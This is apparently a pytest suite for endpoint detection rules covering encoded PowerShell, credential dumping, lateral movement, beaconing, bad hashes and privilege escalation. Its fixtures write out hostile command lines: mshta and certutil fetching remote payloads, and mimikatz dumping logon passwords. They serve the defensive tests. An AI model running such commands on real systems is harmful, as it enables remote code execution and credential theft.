"""Tests for detection rules: trigger, non-trigger, and boundary cases."""

import pytest

from src.detection import detect_all
from src.models import EndpointEvent
from src.telemetry import generate

N = 0


def ev(minutes, **kw):
    global N
    N += 1
    base = dict(event_id=f"T-{N:04d}", timestamp=f"2026-12-07T08:{minutes:02d}:00",
                host="WS-014", user="jdoe", source="endpoint", event_type="process")
    base.update(kw)
    return EndpointEvent(**base)


def net(minutes, dst_ip, dst_port=443, host="WS-014"):
    return ev(minutes, event_type="network", source="network",
              process_name="update.exe", dst_ip=dst_ip, dst_port=dst_port, host=host)


# --- suspicious process -----------------------------------------------------

def test_powershell_enc_is_critical():
    alerts = detect_all([ev(10, process_name="powershell.exe",
                            command_line="powershell.exe -enc SQBFAFgA")])
    assert len(alerts) == 1
    assert alerts[0].rule == "suspicious_process"
    assert alerts[0].severity == "Critical"
    assert alerts[0].mitre_id == "T1059.001"


def test_powershell_encodedcommand_is_critical():
    alerts = detect_all([ev(10, process_name="powershell.exe",
                            command_line="powershell -EncodedCommand aGVsbG8=")])
    assert len(alerts) == 1 and alerts[0].severity == "Critical"


def test_rundll32_javascript_is_high():
    alerts = detect_all([ev(10, process_name="rundll32.exe",
                            command_line='rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication "')])
    assert len(alerts) == 1 and alerts[0].severity == "High"


def test_mshta_http_is_high():
    alerts = detect_all([ev(10, process_name="mshta.exe",
                            command_line="mshta.exe http://185.220.101.47/p.hta")])
    assert len(alerts) == 1 and alerts[0].severity == "High"


def test_certutil_urlcache_is_high():
    alerts = detect_all([ev(10, process_name="certutil.exe",
                            command_line="certutil.exe -urlcache -f http://x/y.exe")])
    assert len(alerts) == 1 and alerts[0].severity == "High"


def test_benign_powershell_does_not_fire():
    alerts = detect_all([ev(10, process_name="powershell.exe",
                            command_line="powershell.exe -NoProfile -Command Get-Service")])
    assert alerts == []


def test_benign_rundll32_does_not_fire():
    alerts = detect_all([ev(10, process_name="rundll32.exe",
                            command_line="rundll32.exe shell32.dll,Control_RunDLL")])
    assert alerts == []


def test_suspicious_process_one_alert_per_event():
    alerts = detect_all([ev(10, process_name="powershell.exe",
                            command_line="powershell.exe -enc abc")])
    assert len(alerts) == 1  # -enc matches one pattern only


# --- credential dumping -----------------------------------------------------

def test_mimikatz_is_critical():
    alerts = detect_all([ev(10, process_name="mimikatz.exe",
                            command_line="mimikatz.exe sekurlsa::logonpasswords")])
    assert len(alerts) == 1
    assert alerts[0].rule == "credential_dumping"
    assert alerts[0].severity == "Critical"
    assert alerts[0].mitre_id == "T1003.001"


def test_lsass_in_command_line_fires():
    alerts = detect_all([ev(10, process_name="update.exe",
                            command_line="update.exe --dump-lsass")])
    assert len(alerts) == 1 and alerts[0].rule == "credential_dumping"


def test_dump_events_group_into_one_alert_per_host():
    alerts = detect_all([
        ev(10, process_name="mimikatz.exe", command_line="mimikatz.exe sekurlsa::logonpasswords"),
        ev(12, process_name="update.exe", command_line="update.exe --dump-lsass"),
    ])
    assert len(alerts) == 1 and alerts[0].event_count == 2


def test_normal_process_does_not_dump():
    alerts = detect_all([ev(10, process_name="chrome.exe", command_line="chrome.exe")])
    assert alerts == []


# --- lateral movement -------------------------------------------------------

def _lateral(n_hosts, start=10):
    return [net(start + i * 4, f"10.0.4.{20 + i}", 445 if i % 2 == 0 else 5985)
            for i in range(n_hosts)]


def test_lateral_two_hosts_is_no_alert():
    assert detect_all(_lateral(2)) == []


def test_lateral_three_hosts_is_high():
    alerts = detect_all(_lateral(3))
    assert len(alerts) == 1 and alerts[0].severity == "High"
    assert alerts[0].mitre_id == "T1021.002"


def test_lateral_six_hosts_is_critical():
    alerts = detect_all(_lateral(6))
    assert len(alerts) == 1 and alerts[0].severity == "Critical"


def test_lateral_same_host_repeated_is_no_alert():
    alerts = detect_all([net(10 + i, "10.0.4.21", 445) for i in range(5)])
    assert alerts == []


def test_external_445_is_not_lateral_movement():
    alerts = detect_all([net(10 + i * 4, f"203.0.113.{i}", 445) for i in range(4)])
    assert alerts == []


# --- beaconing --------------------------------------------------------------

def _beacons(n, gap_min=1, dst_ip="185.220.101.47"):
    return [net(i * gap_min, dst_ip) for i in range(n)]


def test_beaconing_eight_regular_is_high():
    alerts = detect_all(_beacons(8))
    assert len(alerts) == 1 and alerts[0].severity == "High"
    assert alerts[0].mitre_id == "T1071.001"


def test_beaconing_five_is_minimum():
    assert len(detect_all(_beacons(5))) == 1


def test_beaconing_four_is_no_alert():
    assert detect_all(_beacons(4)) == []


def test_beaconing_irregular_timing_is_no_alert():
    events = [net(m, "185.220.101.47") for m in (0, 1, 9, 10, 25, 26)]
    assert detect_all(events) == []


def test_beaconing_too_fast_is_no_alert():
    # Gaps of 10 s are below the 30 s minimum: not beacon-like.
    events = []
    for i in range(6):
        e = net(0, "185.220.101.47")
        e.timestamp = f"2026-12-07T08:00:{i * 10:02d}"
        events.append(e)
    assert detect_all(events) == []


def test_normal_browsing_is_not_beaconing():
    events = [net(m, "93.184.216.34") for m in (0, 7, 30, 41)]
    assert detect_all(events) == []


# --- known bad hash ---------------------------------------------------------

def test_known_bad_hash_is_critical():
    from src.models import KNOWN_BAD_HASHES
    bad = sorted(KNOWN_BAD_HASHES)[0]
    alerts = detect_all([ev(10, event_type="file", process_name="mshta.exe",
                            file_path=r"C:\Temp\update.exe", file_hash=bad)])
    assert len(alerts) == 1 and alerts[0].severity == "Critical"
    assert alerts[0].mitre_id == "T1105"


def test_unknown_hash_does_not_fire():
    alerts = detect_all([ev(10, event_type="file", file_hash="f" * 64)])
    assert alerts == []


# --- privilege escalation ---------------------------------------------------

def test_system_child_of_explorer_is_high():
    alerts = detect_all([ev(10, process_name="update.exe",
                            parent_process="explorer.exe", integrity="SYSTEM")])
    assert len(alerts) == 1 and alerts[0].severity == "High"
    assert alerts[0].mitre_id == "T1068"


def test_system_child_of_service_does_not_fire():
    alerts = detect_all([ev(10, process_name="svchost.exe",
                            parent_process="services.exe", integrity="SYSTEM")])
    assert alerts == []


def test_medium_integrity_does_not_fire():
    alerts = detect_all([ev(10, process_name="update.exe",
                            parent_process="explorer.exe", integrity="Medium")])
    assert alerts == []


# --- whole datasets ---------------------------------------------------------

def test_normal_dataset_has_no_alerts():
    assert detect_all(generate("normal")) == []


def test_attack_dataset_alert_counts():
    alerts = detect_all(generate("attack"))
    assert len(alerts) == 8
    rules = sorted(a.rule for a in alerts)
    assert rules == ["beaconing", "credential_dumping", "known_bad_hash",
                     "lateral_movement", "privilege_escalation",
                     "suspicious_process", "suspicious_process",
                     "suspicious_process"]
    severities = {a.severity for a in alerts}
    assert severities == {"Critical", "High"}


def test_attack_dataset_severity_breakdown():
    from collections import Counter
    counts = Counter(a.severity for a in detect_all(generate("attack")))
    assert counts == {"Critical": 3, "High": 5}


def test_mixed_dataset_alert_counts():
    from collections import Counter
    alerts = detect_all(generate("mixed"))
    assert len(alerts) == 6
    assert Counter(a.rule for a in alerts) == {
        "suspicious_process": 3, "known_bad_hash": 1,
        "lateral_movement": 1, "beaconing": 1}
    assert Counter(a.severity for a in alerts) == {"Critical": 2, "High": 4}


def test_detect_all_numbers_alerts_in_severity_order():
    alerts = detect_all(generate("attack"))
    assert alerts[0].alert_id == "ALT-001"
    assert alerts[0].severity == "Critical"
    assert [a.alert_id for a in alerts] == [f"ALT-{i:03d}" for i in range(1, 9)]


def test_rule_filter_limits_rules():
    alerts = detect_all(generate("attack"), rules=["beaconing"])
    assert len(alerts) == 1 and alerts[0].rule == "beaconing"
